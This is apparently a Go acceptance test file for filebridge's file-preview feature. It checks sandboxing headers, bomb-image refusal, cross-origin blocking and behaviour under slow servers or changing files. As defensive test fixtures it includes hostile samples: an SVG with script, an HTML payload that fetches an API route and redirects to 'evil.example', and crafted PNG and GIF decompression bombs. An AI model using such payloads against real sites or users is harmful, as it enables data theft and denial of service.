//go:build unix

package acceptance

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"image"
	"image/color"
	"image/color/palette"
	"image/gif"
	"image/png"
	"io"
	"maps"
	"math/rand/v2"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/dogukanveziroglu/filebridge/internal/preview"
	"github.com/dogukanveziroglu/filebridge/internal/s3test"
	"github.com/dogukanveziroglu/filebridge/internal/testssh"
	"github.com/dogukanveziroglu/filebridge/internal/wire"
)

// These tests look into files, as the page and the commands info and cat do. See docs/design/browser.md, section 3, "Details and preview".

// diskFor is a folder of this computer without another connection in front of it: these tests look into encrypted folders of their own.
func diskFor(e *engine, root string) *place {
	e.t.Helper()
	return &place{engine: e, root: root, connection: e.add("local", root, nil)}
}

// meter stands in front of a server and counts what comes from it.
type meter struct {
	net.Listener
	bytes atomic.Int64
}

func inFrontOf(t *testing.T, address string) *meter {
	t.Helper()
	m := &meter{Listener: listen(t)}
	go func() {
		for {
			in, err := m.Accept()
			if err != nil {
				return
			}
			go func() {
				defer in.Close()
				out, err := net.Dial("tcp", address)
				if err != nil {
					return
				}
				defer out.Close()
				go func() {
					_, _ = io.Copy(out, in)
					_ = out.Close()
				}()
				part := make([]byte, 16<<10)
				for {
					n, err := out.Read(part)
					m.bytes.Add(int64(n))
					if _, writeErr := in.Write(part[:n]); err != nil || writeErr != nil {
						return
					}
				}
			}()
		}
	}()
	return m
}

// photo is a real picture of about n bytes, which nobody can pack.
func photo(t *testing.T, n int) string {
	t.Helper()
	random := rand.New(rand.NewPCG(1, 2))
	side := 1
	for side*side*3 < n {
		side++
	}
	p := image.NewRGBA(image.Rect(0, 0, side, side))
	for y := range side {
		for x := range side {
			v := random.Uint32()
			p.SetRGBA(x, y, color.RGBA{uint8(v), uint8(v >> 8), uint8(v >> 16), 255})
		}
	}
	var b bytes.Buffer
	if err := png.Encode(&b, p); err != nil {
		t.Fatal(err)
	}
	return b.String()
}

// bomb is a small PNG that says that it has 100,000 × 100,000 pixels.
func bomb(t *testing.T) string {
	content := []byte(photo(t, 3000))
	copy(content[16:], []byte{0, 1, 0x86, 0xa0, 0, 1, 0x86, 0xa0})
	return string(content)
}

// lateBomb is a GIF that says only behind the part that is read first how large its second picture is.
func lateBomb(t *testing.T) string {
	const side = 600
	random := rand.New(rand.NewPCG(1, 2))
	one := image.NewPaletted(image.Rect(0, 0, side, side), palette.Plan9)
	for i := range one.Pix {
		one.Pix[i] = uint8(random.Uint32())
	}
	var b bytes.Buffer
	if err := gif.EncodeAll(&b, &gif.GIF{Image: []*image.Paletted{one, one}, Delay: []int{1, 1}}); err != nil {
		t.Fatal(err)
	}
	at := bytes.LastIndex(b.Bytes(), []byte{0x2c, 0, 0, 0, 0, side & 0xff, side >> 8, side & 0xff, side >> 8})
	if at < preview.First {
		t.Fatalf("the second picture is at %d", at)
	}
	copy(b.Bytes()[at+5:], []byte{0xff, 0xff, 0xff, 0xff})
	return b.String()
}

const (
	evilSVG  = `<svg xmlns="http://www.w3.org/2000/svg" onload="top.document.title='gone'"><script>top.document.title='gone'</script></svg>`
	evilPage = `<!DOCTYPE html><title>x</title><script>fetch('/v1/connections').then(r => location = 'http://evil.example/' + r.status)</script>`
)

type shownFile struct {
	wire.Preview
	content string
}

// previewOf asks for a preview as the page does, and checks what holds for every answer.
func (b *browser) previewOf(id string, query url.Values) (shownFile, *wire.Error) {
	b.t.Helper()
	req, err := http.NewRequestWithContext(b.t.Context(), http.MethodGet, b.address+"/v1/connections/"+id+"/preview?"+query.Encode(), nil)
	if err != nil {
		b.t.Fatal(err)
	}
	req.Header.Set("Authorization", "Bearer "+b.token)
	req.Header.Set("Sec-Fetch-Site", "same-origin")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		b.t.Fatal(err)
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(resp.Body)
	if err != nil {
		b.t.Fatal(err)
	}
	if got := resp.Header.Get("Cache-Control") + " " + resp.Header.Get("X-Content-Type-Options"); got != "no-store nosniff" {
		b.t.Errorf("%s: the answer can be kept or taken for something else: %s", query, got)
	}
	if resp.StatusCode != http.StatusOK {
		var failed wire.ErrorBody
		if err := json.Unmarshal(data, &failed); err != nil {
			b.t.Fatalf("%s: %s: %.200q", query, resp.Status, data)
		}
		return shownFile{}, failed.Error.AsError()
	}
	for name, want := range sealedOff {
		if got := resp.Header.Get(name); got != want {
			b.t.Errorf("%s: the header %s is %q, want %q", query, name, got, want)
		}
	}
	line, content, _ := bytes.Cut(data, []byte("\n"))
	var shown shownFile
	if err := json.Unmarshal(line, &shown.Preview); err != nil || shown.Bytes != int64(len(content)) {
		b.t.Fatalf("%s: %v, %d bytes after %.300q", query, err, len(content), line)
	}
	shown.content = string(content)
	return shown, nil
}

// sealedOff are the headers of every answer with bytes of a file.
var sealedOff = map[string]string{
	"Content-Type": "application/octet-stream", "Content-Disposition": "attachment", "X-Frame-Options": "DENY",
	"Content-Security-Policy": "default-src 'none'; sandbox; frame-ancestors 'none'", "Cross-Origin-Resource-Policy": "same-origin", "Cross-Origin-Opener-Policy": "same-origin",
}

// inList is what the page sends of a row.
func inList(t *testing.T, l wire.Listing, name string) url.Values {
	t.Helper()
	for _, e := range l.Entries {
		if e.Name != name {
			continue
		}
		q := url.Values{"path": {e.Path}}
		if e.Size != nil {
			q.Set("size", strconv.FormatInt(*e.Size, 10))
			if e.MTime != nil {
				q.Set("mtime", e.MTime.Format(time.RFC3339Nano))
			}
		}
		return q
	}
	t.Fatalf("the list has no %q: %+v", name, l)
	return nil
}

// Over every kind of server the bytes decide, and only those that are needed come from there.
func TestPreviewEverywhere(t *testing.T) {
	picture, large := photo(t, 1_500_000), strings.Repeat("a line of a long log, şığ\n", 1_600_000) // 42 MB
	files := map[string]string{
		"photo.png": picture, "photo.txt": picture, "log.txt": large, "movie.mp4": "\x00\x00\x00\x18ftypmp42" + large, "huge.png": picture + large,
		"bomb.png": bomb(t), "evil.svg": evilSVG, "evil.png": evilSVG, "page.html": evilPage, "zero.txt": "a\x00b", "none.png": "\x89PNG\r\n\x1a\nnothing", "empty.txt": "",
		"report.pdf": "%PDF-1.7 /JS (app.alert(1))", "late.gif": lateBomb(t),
	}
	want := map[string]struct {
		kind, format, refused string
		content               string
		most                  int64 // of what comes from the server for it, beside what every question needs
	}{
		"photo.png": {"picture", "png", "", picture, int64(len(picture))}, "photo.txt": {"picture", "png", "", picture, int64(len(picture))},
		"log.txt": {"text", "UTF-8", "", "", preview.First}, "movie.mp4": {"nothing", "a film", "this is a film, and filebridge shows only pictures and texts", "", preview.First},
		"huge.png": {"nothing", "png", "this picture is larger than 20 MB, so it was not loaded for a preview", "", preview.First},
		"bomb.png": {"nothing", "png", "this picture has 100,000 × 100,000 pixels, and a browser would need too much memory for it", "", 10_000},
		"late.gif": {"nothing", "gif", "this picture has 65,535 × 65,535 pixels, and a browser would need too much memory for it", "", int64(len(files["late.gif"]))},
		"evil.svg": {"text", "UTF-8", "", evilSVG, 1000}, "evil.png": {"text", "UTF-8", "", evilSVG, 1000}, "page.html": {"text", "UTF-8", "", evilPage, 1000},
		"zero.txt":   {"nothing", "", "filebridge does not know what this is; it is neither a PNG, JPEG, GIF or WebP picture nor a text in UTF-8 or UTF-16", "", 1000},
		"none.png":   {"nothing", "png", "this file begins like a picture, but nobody can read the rest of it", "", 1000},
		"empty.txt":  {"nothing", "", "this file is empty", "", 1000},
		"report.pdf": {"nothing", "a PDF document", "this is a PDF document, and filebridge shows only pictures and texts", "", 1000},
	}
	check := func(t *testing.T, e *engine, id string, isSealed bool, m *meter, requests func() string) {
		page := e.signIn()
		l, err := e.list(id, "")
		if err != nil {
			t.Fatal(err)
		}
		for _, name := range slices.Sorted(maps.Keys(want)) {
			want := want[name]
			var before int64
			if m != nil {
				before = m.bytes.Load()
			}
			requests()
			shown, failed := page.previewOf(id, inList(t, l, name))
			if failed != nil {
				t.Errorf("%s: %v", name, failed)
				continue
			}
			said := ""
			if shown.Refused != nil {
				said = shown.Refused.Message
			}
			if want.kind == "text" && want.content == "" {
				if !strings.HasPrefix(large, shown.content) || len(shown.content) < 192<<10-28 || shown.Whole {
					t.Errorf("%s: got %d bytes, whole: %t", name, len(shown.content), shown.Whole)
				}
			} else if shown.content != want.content || !shown.Whole && said == "" {
				t.Errorf("%s: got %d bytes that are not those of the file, whole: %t", name, len(shown.content), shown.Whole)
			}
			if shown.Kind != want.kind || shown.Format != want.format || said != want.refused || *shown.Size != int64(len(files[name])) {
				t.Errorf("%s: got %+v, %q", name, shown.Preview, said)
			}
			var info wire.Info
			if err := e.do(http.MethodGet, "/v1/connections/"+id+"/info?kind=file&path="+url.QueryEscape(name), nil, &info); err != nil || info.Kind != wire.File || info.Name != name ||
				info.Size == nil || *info.Size != int64(len(files[name])) || info.MTime == nil || info.Shown == "" || info.Encrypted != isSealed || isSealed && len(info.Hashes)+len(info.More) > 0 {
				t.Errorf("the details of %s are %+v, %v", name, info, err)
			}
			if m != nil {
				got := m.bytes.Load() - before
				t.Logf("%-10s %9d of %9d bytes %s", name, got, len(files[name]), requests())
				if most := want.most + want.most/20 + 20_000 + perAnswer; got > most {
					t.Errorf("%s: the server has sent %d bytes, and %d are enough", name, got, most)
				}
			}
		}
	}
	none := func() string { return "" }
	atServer := func(name string, test func(t *testing.T)) {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			test(t)
		})
	}
	atServer("this computer", func(t *testing.T) {
		p := diskFor(start(t), t.TempDir())
		put(t, p.root, files)
		check(t, p.engine, p.connection, false, nil, none)
	})
	for name, program := range map[string]func(t *testing.T) string{"SFTP": func(*testing.T) string { return "" }, "OpenSSH": func(t *testing.T) string { return testssh.OpenSSH(t) }} {
		for _, isSealed := range []bool{false, true} {
			title := name
			if isSealed {
				title += ", encrypted"
			}
			atServer(title, func(t *testing.T) {
				e, root := start(t), t.TempDir()
				server := testssh.Start(t, testssh.Config{Dir: root, Program: program(t)})
				m := inFrontOf(t, server.Addr())
				options := server.Options()
				options["host"], options["port"], _ = net.SplitHostPort(m.Addr().String())
				id := e.addTrustedWith(options)
				if isSealed {
					id = e.sealedOn(id, root)
				}
				put(t, root, files)
				check(t, e, id, isSealed, m, none)
			})
		}
	}
	atServer("WebDAV", func(t *testing.T) {
		e, root := start(t), t.TempDir()
		put(t, root, files)
		m := inFrontOf(t, strings.TrimPrefix(startDavServer(t, root).URL, "http://"))
		check(t, e, e.add("webdav", "", map[string]string{"url": "http://" + m.Addr().String(), "user": "me", "pass": "dav-pass-1"}), false, m, none)
	})
	for _, isSealed := range []bool{false, true} {
		title := map[bool]string{false: "S3", true: "S3, encrypted"}[isSealed]
		atServer(title, func(t *testing.T) {
			e, server := start(t), s3test.Start(t)
			m := inFrontOf(t, strings.TrimPrefix(server.URL, "http://"))
			options := server.Options()
			options["endpoint"], options["secret_access_key"] = "http://"+m.Addr().String(), s3Secret
			id, root := e.add("s3", s3test.Bucket, options), t.TempDir()
			if isSealed {
				id = e.sealedOn(id, root)
			}
			put(t, root, files)
			err := filepath.WalkDir(root, func(name string, d os.DirEntry, err error) error {
				if err == nil && !d.IsDir() {
					data, readErr := os.ReadFile(name)
					server.Put(strings.TrimPrefix(name, root+"/"), string(data))
					err = readErr
				}
				return err
			})
			if err != nil {
				t.Fatal(err)
			}
			last := server.Requests()
			check(t, e, id, isSealed, m, func() string {
				now, said := server.Requests(), []string{}
				for what, n := range now {
					if n -= last[what]; n > 0 {
						said = append(said, fmt.Sprintf("%d %s", n, what))
					}
				}
				last = now
				slices.Sort(said)
				return strings.Join(said, ", ")
			})
		})
	}
	for name, server := range realServers {
		if name == "Samba with wide links" {
			continue
		}
		atServer(name, func(t *testing.T) {
			log := filepath.Join(t.TempDir(), "log")
			if server.program == "vsftpd" {
				server.command = vsftpd("xferlog_enable=YES", "vsftpd_log_file="+log)
			}
			p := server.start(start(t))
			put(t, p.root, files)
			check(t, p.engine, p.connection, false, nil, none)
			if server.program != "vsftpd" {
				return
			}
			// The server counts what it has given to the system, which can have more in store than it has sent.
			text, err := os.ReadFile(log)
			if err != nil {
				t.Fatal(err)
			}
			for _, line := range regexp.MustCompile(`(OK|FAIL) DOWNLOAD: .*/([^/]*)", (\d+) bytes`).FindAllStringSubmatch(string(text), -1) {
				name := line[2]
				sent, _ := strconv.ParseInt(line[3], 10, 64)
				t.Logf("%-10s %9d of %9d bytes, %s", name, sent, len(files[name]), line[1])
				if sent > want[name].most+8<<20 {
					t.Errorf("%s: the server has sent %d bytes", name, sent)
				}
			}
		})
	}
}

// perAnswer is what the servers say beside the content: the packets of SSH, the properties of WebDAV, the headers.
const perAnswer = 10_000

// sealedOn makes an encrypted folder of everything that a connection shows, which is empty so far.
func (e *engine) sealedOn(id, root string) string {
	e.t.Helper()
	encryptFolder(e.t, root, vaultPassword, map[string]string{})
	answer, err := e.Raw(e.t.Context(), http.MethodPost, "/v1/connections", wire.NewConnection{Label: "sealed", Type: "crypt",
		Options: map[string]string{"password": vaultPassword}, BuildsOn: []wire.Reference{{Connection: id}}})
	var made wire.Created
	if err := errors.Join(err, json.Unmarshal(answer, &made)); err != nil {
		e.t.Fatal(err)
	}
	e.secrets = append(e.secrets, vaultPassword)
	return made.ID
}

// Nobody but a page of filebridge itself gets to a file, in whatever way another page asks, and that page gets no more than a preview.
func TestPreviewIsForThePageAlone(t *testing.T) {
	t.Parallel()
	p := diskFor(start(t), t.TempDir())
	put(t, p.root, map[string]string{"secret.html": evilPage})
	page := p.signIn()
	for _, route := range []string{"/preview?path=secret.html", "/content?path=secret.html&from=0&to=100", "/info?path=secret.html", "/checksum?path=secret.html"} {
		at := "/v1/connections/" + p.connection + route
		for name, test := range map[string]struct {
			method  string
			headers map[string]string
			status  int
		}{
			// Whatever a page can do without a script of ours has no token: a picture, a frame, a script, a link, a new window, a form.
			"an address in a new window":   {"GET", map[string]string{"Authorization": "", "Origin": "", "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate"}, http.StatusUnauthorized},
			"a link on a page of ours":     {"GET", map[string]string{"Authorization": "", "Origin": ""}, http.StatusUnauthorized},
			"a picture on another page":    {"GET", map[string]string{"Authorization": "", "Origin": "", "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Dest": "image"}, http.StatusForbidden},
			"a frame at another port":      {"GET", map[string]string{"Authorization": "", "Origin": "", "Sec-Fetch-Site": "same-site", "Sec-Fetch-Dest": "iframe"}, http.StatusForbidden},
			"a script that has the token":  {"GET", map[string]string{"Origin": "http://evil.example"}, http.StatusForbidden},
			"one that hides where it is":   {"GET", map[string]string{"Origin": "null", "Sec-Fetch-Site": "cross-site"}, http.StatusForbidden},
			"another name of the computer": {"GET", map[string]string{"Host": "evil.example"}, http.StatusMisdirectedRequest},
			"a form":                       {"POST", map[string]string{"Authorization": "", "Origin": "http://evil.example", "Sec-Fetch-Site": "cross-site"}, http.StatusForbidden},
		} {
			resp := page.do(test.method, at, test.headers, nil, nil)
			if resp.StatusCode != test.status || resp.Header.Get("Content-Type") != "application/json" || resp.Header.Get("Access-Control-Allow-Origin") != "" {
				t.Errorf("%s, %s: %s, %q", name, route, resp.Status, resp.Header)
			}
		}
	}
	var refused wire.ErrorBody
	if resp := page.do("GET", "/v1/connections/"+p.connection+"/content?path=secret.html&from=0&to=100", nil, nil, &refused); resp.StatusCode != http.StatusBadRequest ||
		refused.Error.Message != "the web screens get only previews of files; use: filebridge cat ID:PATH" {
		t.Errorf("the page reads a file: %s, %+v", resp.Status, refused)
	}
	// The files of the engine have the keys of everything.
	name := strings.TrimPrefix(p.sealed(), "/")
	size := strconv.Itoa(len(read(t, p.sealed())))
	for _, query := range []url.Values{{"path": {name}}, {"path": {name}, "size": {size}}} { // the second one asks nobody what it is
		if _, failed := page.previewOf(wire.LocalID, query); failed == nil || failed.Code != wire.CodeBadRequest {
			t.Errorf("the page looks into the store: %v", failed)
		}
	}
	for _, route := range []string{"/info", "/checksum"} {
		if resp := page.do("GET", "/v1/connections/"+wire.LocalID+route+"?path="+url.QueryEscape(name), nil, nil, &refused); resp.StatusCode != http.StatusBadRequest {
			t.Errorf("%s of the store: %s", route, resp.Status)
		}
	}
	if out, errOut, code := p.run("", "cat", p.sealed()); code == 0 || out != "" {
		t.Errorf("cat of the store: %s%s", out, errOut)
	}
}

// Each answer is from one version of the file: that of the row, from its first byte to its last.
func TestPreviewOfAFileThatChanges(t *testing.T) {
	t.Parallel()
	e := start(t)
	server, hooks := hookedServer(t)
	first, second := photo(t, 1_000_000), photo(t, 1_100_000)
	server.WriteFile("/a.png", first)
	server.WriteFile("/notes.txt", "one")
	id, page := e.addTrusted(server), e.signIn()
	l, err := e.list(id, "")
	if err != nil {
		t.Fatal(err)
	}
	picture, notes := inList(t, l, "a.png"), inList(t, l, "notes.txt")

	server.WriteFile("/notes.txt", "another")
	if shown, failed := page.previewOf(id, notes); failed == nil || failed.Code != wire.CodeChanged || shown.content != "" {
		t.Errorf("another file than in the list: %+v, %v", shown, failed)
	}
	var once atomic.Bool
	hooks.set(func() {
		hooks.read = func(_ string, offset int64) error {
			if offset > 500_000 && once.CompareAndSwap(false, true) {
				server.WriteFile("/a.png", second)
			}
			return nil
		}
	})
	if shown, failed := page.previewOf(id, picture); failed == nil || failed.Code != wire.CodeChanged || shown.content != "" || !once.Load() {
		t.Errorf("a picture that changes in the middle: %d bytes, %v", len(shown.content), failed)
	}
	if shown, failed := page.previewOf(id, url.Values{"path": {"a.png"}}); failed != nil || shown.content != second {
		t.Errorf("the picture of now: %d bytes, %v", len(shown.content), failed)
	}
	server.Remove("/a.png")
	if _, failed := page.previewOf(id, picture); failed == nil || failed.Code != wire.CodePathNotFound {
		t.Errorf("a picture that is gone: %v", failed)
	}
	server.Mkdir("/folder")
	if _, failed := page.previewOf(id, url.Values{"path": {"folder"}}); failed == nil || failed.Code != wire.CodeBadRequest {
		t.Errorf("a folder: %v", failed)
	}
}

// Whoever goes through a list with the arrow keys leaves most files before their answer. Nobody opens those at the server.
func TestManyPreviews(t *testing.T) {
	t.Parallel()
	e := start(t)
	server, hooks := hookedServer(t)
	for i := range 40 {
		server.WriteFile(fmt.Sprintf("/%02d.txt", i), "text")
	}
	id, page := e.addTrusted(server), e.signIn()
	held, open := make(chan struct{}), make(chan struct{})
	var opened atomic.Int64
	hooks.set(func() {
		hooks.read = func(string, int64) error {
			if opened.Add(1) == 1 {
				close(held)
				<-open
			}
			return nil
		}
	})
	ends := make(chan *wire.Error, 1)
	go func() {
		_, failed := page.previewOf(id, url.Values{"path": {"00.txt"}, "size": {"4"}})
		ends <- failed
	}()
	<-held
	for i := 1; i < 39; i++ {
		ctx, leave := context.WithTimeout(t.Context(), 20*time.Millisecond)
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, fmt.Sprintf("%s/v1/connections/%s/preview?path=%02d.txt&size=4", page.address, id, i), nil)
		if err != nil {
			t.Fatal(err)
		}
		req.Header.Set("Authorization", "Bearer "+page.token)
		if resp, err := http.DefaultClient.Do(req); err == nil {
			resp.Body.Close()
			t.Errorf("number %d has an answer while the first one is still read", i)
		}
		leave()
	}
	close(open)
	if failed := <-ends; failed != nil {
		t.Errorf("the first one: %v", failed)
	}
	before := opened.Load()
	if shown, failed := page.previewOf(id, url.Values{"path": {"39.txt"}, "size": {"4"}}); failed != nil || shown.content != "text" {
		t.Errorf("the last one: %+v, %v", shown, failed)
	}
	if n := opened.Load(); n > before+3 {
		t.Errorf("%d reads for the last file, and %d for the first one", n-before, before)
	}
}

// The engine has at most two pictures in memory, however many somebody asks for.
func TestMemoryOfPreviews(t *testing.T) {
	t.Parallel()
	p := diskFor(start(t), t.TempDir())
	picture := photo(t, 19<<20)
	put(t, p.root, map[string]string{"large.png": picture})
	page := p.signIn()
	query := url.Values{"path": {"large.png"}}
	places := []string{p.connection} // at each of them, one file is read at a time anyway
	for range 15 {
		places = append(places, p.add("local", p.root, nil))
	}
	if _, failed := page.previewOf(p.connection, query); failed != nil {
		t.Fatal(failed)
	}
	before := p.peakMemory()
	var all sync.WaitGroup
	for _, id := range places {
		all.Go(func() {
			if shown, failed := page.previewOf(id, query); failed != nil || shown.content != picture {
				t.Errorf("got %d bytes, %v", len(shown.content), failed)
			}
		})
	}
	all.Wait()
	if after := p.peakMemory(); after > before+200<<20 {
		t.Errorf("the engine has used %d MiB for one, and %d MiB for 16", before>>20, after>>20)
	} else {
		t.Logf("%d MiB for one, and %d MiB for 16", before>>20, after>>20)
	}
}

// A server that says nothing keeps nobody waiting for ever, and the next look at another server does not wait for it.
func TestPreviewOfASilentServer(t *testing.T) {
	t.Parallel()
	e := start(t)
	server := testssh.Start(t, testssh.Config{})
	server.WriteFile("/a.txt", "text")
	id, page := e.addTrusted(server), e.signIn()
	other := diskFor(e, t.TempDir())
	put(t, other.root, map[string]string{"b.txt": "here"})
	if _, failed := page.previewOf(id, url.Values{"path": {"a.txt"}, "size": {"4"}}); failed != nil {
		t.Fatal(failed)
	}
	server.Freeze()
	defer server.Unfreeze()
	began := time.Now()
	ended := make(chan *wire.Error, 1)
	go func() {
		_, failed := page.previewOf(id, url.Values{"path": {"a.txt"}, "size": {"4"}})
		ended <- failed
	}()
	time.Sleep(200 * time.Millisecond)
	if shown, failed := page.previewOf(other.connection, url.Values{"path": {"b.txt"}}); failed != nil || shown.content != "here" || time.Since(began) > 10*time.Second {
		t.Errorf("another server: %+v, %v after %s", shown, failed, time.Since(began))
	}
	failed := <-ended
	if failed == nil || failed.Code != wire.CodeRemoteTimeout || time.Since(began) > 45*time.Second {
		t.Errorf("a silent server: %v after %s", failed, time.Since(began))
	}
	t.Logf("%v after %s", failed, time.Since(began).Round(time.Second))
}

// If an option allows only so many connections, a copy gets all of them, and a preview waits until one is free.
func TestPreviewGoesAfterACopy(t *testing.T) {
	t.Parallel()
	e := start(t)
	server, hooks := hookedServer(t)
	server.WriteFile("/a.txt", "text")
	options := server.Options()
	options["connections"] = "1"
	id, page := e.addTrustedWith(options), e.signIn()
	source, _ := folder(t, 6)
	hooks.set(func() { hooks.write = slowly })
	copied := e.copy(wire.KeepBoth, wire.Location{Connection: id}, wire.Location{Connection: wire.LocalID, Path: strings.TrimPrefix(source, "/") + "/files"})
	e.halfWay(copied, 1)
	shown, failed := page.previewOf(id, url.Values{"path": {"a.txt"}, "size": {"4"}})
	now := e.transfer(http.MethodGet, copied, "")
	switch {
	case failed != nil && failed.Code == wire.CodeInUse:
	case failed != nil || shown.content != "text":
		t.Errorf("got %+v, %v", shown, failed)
	case now.State != wire.TransferFinished:
		t.Errorf("the preview has had the only connection while %d of %d files were copied", now.Files.Done, now.Files.Total)
	}
	t.Logf("%v, and the copy is %s", failed, now.State)
	e.complete(copied)
	if shown, failed := page.previewOf(id, url.Values{"path": {"a.txt"}, "size": {"4"}}); failed != nil || shown.content != "text" {
		t.Errorf("after the copy: %+v, %v", shown, failed)
	}
}

// A copy that comes later does not wait for the end of a preview either. That gives the only connection back, and begins once more.
func TestCopyEndsAPreview(t *testing.T) {
	t.Parallel()
	e := start(t)
	server, hooks := hookedServer(t)
	picture := photo(t, 2<<20)
	server.WriteFile("/a.png", picture)
	options := server.Options()
	options["connections"] = "1"
	id, page := e.addTrustedWith(options), e.signIn()
	begun, isCopied := make(chan struct{}), atomic.Bool{}
	var once sync.Once
	hooks.set(func() {
		hooks.read = func(_ string, offset int64) error {
			if offset < preview.First || isCopied.Load() {
				return nil
			}
			once.Do(func() { close(begun) })
			time.Sleep(200 * time.Millisecond) // the rest of the picture needs many of these
			return nil
		}
	})
	ends := make(chan string, 1)
	go func() {
		shown, failed := page.previewOf(id, url.Values{"path": {"a.png"}})
		if isRight := failed == nil && shown.content == picture; !isRight {
			ends <- fmt.Sprintf("got %d bytes, %v", len(shown.content), failed)
		}
		close(ends)
	}()
	<-begun
	source, _ := folder(t, 1)
	copied := e.copy(wire.KeepBoth, wire.Location{Connection: id}, wire.Location{Connection: wire.LocalID, Path: strings.TrimPrefix(source, "/") + "/files"})
	e.complete(copied)
	select {
	case said := <-ends:
		t.Errorf("the preview was read to its end first; %s", said)
	default:
	}
	isCopied.Store(true)
	if said := <-ends; said != "" {
		t.Error(said)
	}
}

// An old version is shown as it was then, from S3 and from the trash, and nothing is saved or changed for that.
func TestPreviewOfOldVersions(t *testing.T) {
	t.Parallel()
	e := start(t)
	b := inBucket(e, func(w *s3test.Switches) { w.Versions = s3test.Enabled })
	picture, large := photo(t, 900_000), strings.Repeat("old text\n", 1<<20)
	versions := map[string]string{b.server.Put("a", picture).ID: picture, b.server.Put("a", large).ID: large[:preview.First], b.server.Put("a", "").ID: "", b.server.Put("a", lateBomb(t)).ID: ""}
	b.server.Put("a", "now")
	page := e.signIn()
	if _, failed := page.previewOf(b.connection, url.Values{"path": {"a"}}); failed != nil { // the first one asks whether the server lets the user in
		t.Fatal(failed)
	}
	before := b.server.Requests()
	for id, want := range versions {
		if shown, failed := page.previewOf(b.connection, url.Values{"path": {"a"}, "version": {id}}); failed != nil || shown.content != want || (shown.Refused == nil) != (want != "") {
			t.Errorf("an old version with %d bytes: got %d bytes, %+v, %v", len(want), len(shown.content), shown.Preview, failed)
		}
	}
	for what, n := range b.server.Requests() {
		if n -= before[what]; n > 0 {
			t.Logf("%d %s", n, what)
			if what != "GetObject" {
				t.Errorf("%d requests of the kind %s", n, what)
			}
		}
	}
	if _, failed := page.previewOf(b.connection, url.Values{"path": {"a"}, "version": {"none"}}); failed == nil || failed.Code != wire.CodePathNotFound {
		t.Errorf("a version that nobody has: %v", failed)
	}

	p := diskFor(e, t.TempDir())
	put(t, p.root, map[string]string{"new/a.txt": "new", "a.txt": "the old one"})
	if _, errOut, code := e.run("", "cp", "--replace", filepath.Join(p.root, "new", "a.txt"), p.connection+":"); code != 0 {
		t.Fatalf("cp ended with code %d: %s", code, errOut)
	}
	found, err := e.oldVersions(p.connection, "a.txt")
	if err != nil || len(found.Versions) != 1 {
		t.Fatalf("got %+v, %v", found, err)
	}
	if shown, failed := page.previewOf(p.connection, url.Values{"path": {"a.txt"}, "version": {found.Versions[0].ID}}); failed != nil || shown.content != "the old one" {
		t.Errorf("what filebridge has replaced: %+v, %v", shown, failed)
	}
}
